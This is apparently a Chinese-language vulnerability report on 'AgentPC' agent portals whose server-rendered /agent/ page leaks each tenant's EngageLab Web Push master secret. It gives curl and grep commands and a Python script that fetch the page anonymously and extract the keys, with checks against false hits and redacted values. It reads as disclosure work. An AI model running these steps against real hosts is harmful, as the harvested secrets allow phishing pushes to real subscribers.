# AgentPC 代理台 /agent/ SSR 明文内联 EngageLab(JPush) Web Push 主密钥

## 结论
代理台的 `/agent/` 页面由服务端渲染，把每个租户的 EngageLab Web Push 配置直接写进 HTML：

```js
engageLabWebPush:{webKey:"<24hex>",webMasterSecret:"<24hex>"}
```

匿名 GET 即可读取，`webMasterSecret` 是 EngageLab（极光 JPush）Web Push 的**主密钥**，
拿到后可向该租户的浏览器推送订阅者以平台名义群发通知（钓鱼/引流）。

## 前置条件
- 目标为 AgentPC 同构代理台（`/agent/` 能返回带内联配置的 HTML，而非纯前端空壳）。
- 零账号 / 零 Cookie / 零 Token。
- 本机若有系统代理/企业代理，必须绕过（curl `--noproxy '*'`，requests `trust_env=False`），
  否则代理页会返回 200，造成假命中。

## 复现步骤

### 1) 抓 /agent/ 页面
```bash
HOST=daili.example.com
curl -sk --noproxy '*' \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  -o agent.html -w '%{http_code} %{size_download}\n' \
  "https://$HOST/agent/"
```
实测体量约 160~200 KB。

### 2) 直接 grep 判据
```bash
grep -oE 'engageLabWebPush\s*:\s*\{[^}]*\}' agent.html
```
命中形如：
```
engageLabWebPush:{webKey:"<REDACTED>",webMasterSecret:"<REDACTED>"}
```

### 3) 精确提取（Python）
```python
import re, sys

html = open(sys.argv[1], encoding="utf-8", errors="ignore").read()

block = re.search(r'engageLabWebPush\s*:\s*\{[^}]*\}', html)
if not block:
    print("[-] no engageLabWebPush block")
    sys.exit(0)

b = block.group(0)
web_key   = re.search(r'webKey\s*:\s*["\']([^"\']*)["\']', b)
web_secret= re.search(r'webMasterSecret\s*:\s*["\']([^"\']*)["\']', b)

k = web_key.group(1)   if web_key    else ""
s = web_secret.group(1) if web_secret else ""

def ok(x):  # 24 位小写 hex
    return bool(re.fullmatch(r'[0-9a-f]{24}', x or ""))

if ok(k) and ok(s):
    print("[+] HIT  webKey=%s(len=%d)  webMasterSecret=<REDACTED>(len=%d)"
          % (k, len(k), len(s)))
else:
    print("[-] block exists but empty/placeholder: webKey=%r secret_len=%d" % (k, len(s)))
```

### 4) 多租户对照（确认是真实配置而非模板）
同一批站点逐个抓 `/agent/`：
- 真实配置：**每户 webKey/webMasterSecret 不同**，均为 24 位 hex；
- 未配置租户：字段为 `""`（空串），或整块不存在；
- 全部 host 字节级完全一致 → 才怀疑是构建期写死的模板占位。

## 判据
- `HTTP 200` 且 HTML 内 `engageLabWebPush` 块中 `webKey`/`webMasterSecret` 均非空、24 位小写 hex。
- 不同租户密钥不同 → 逐租户真实配置。
- 任一为空串或整块缺失 → 该租户未启用，不算泄露。

## 失败时常见原因
1. **拿到代理页 200**：没加 `--noproxy '*'` / `trust_env=False`，页面其实是代理拦截页。
2. **整块不存在**：目标是纯 SPA，配置在 JS bundle 或 `/cocos/config_data.json` 等处，
   需另找；也可能该租户未启用 Web Push。
3. **字段为空串**：租户没配 EngageLab，不是漏洞。
4. **CDN 返回旧缓存/304 空体**：加 `Cache-Control: no-cache` 或换路径参数重试。
5. **路径不是 `/agent/`**：同族站点还有 `/agent/#/login` 等 hash 路由，但 SSR 外壳仍是 `/agent/`；
   有些站是 `/daili/` 前缀，按实际入口调整。

## 影响与边界
- 泄露的是第三方推送通道凭据，不是后台账号；单独利用面有限（定向推送/钓鱼/品牌滥用）。
- 本条**未调用 EngageLab API** 验证推送权限，也未实际发送通知；若要确认有效性，
  只能用该租户自己的测试订阅者做单发，且需授权——否则会触达真实用户。
- 入库/报告时 `webMasterSecret` 一律脱敏为 `<REDACTED>`，不给原值。